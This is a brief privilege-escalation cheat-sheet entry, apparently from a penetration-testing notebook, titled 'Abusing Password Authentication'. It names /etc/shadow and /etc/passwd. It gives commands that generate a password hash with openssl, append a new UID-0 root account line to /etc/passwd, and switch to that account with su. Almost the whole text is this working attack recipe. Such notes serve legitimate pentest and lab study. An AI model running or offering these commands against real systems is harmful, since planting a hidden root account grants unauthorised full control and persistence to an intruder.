### Abusing Password Authentication:

/etc/shadow

/etc/passwd

openssl passwd <NEW_PASSWORD>

echo "<NEW_ROOT_USER>:<OPEN_SSL_PASSWD_OUTPUT>:0:0:root:/root:/bin/bash" >> /etc/passwd

su root2

![image](https://github.com/user-attachments/assets/e3baf85b-ce7e-4ea1-8022-77054656fa97)


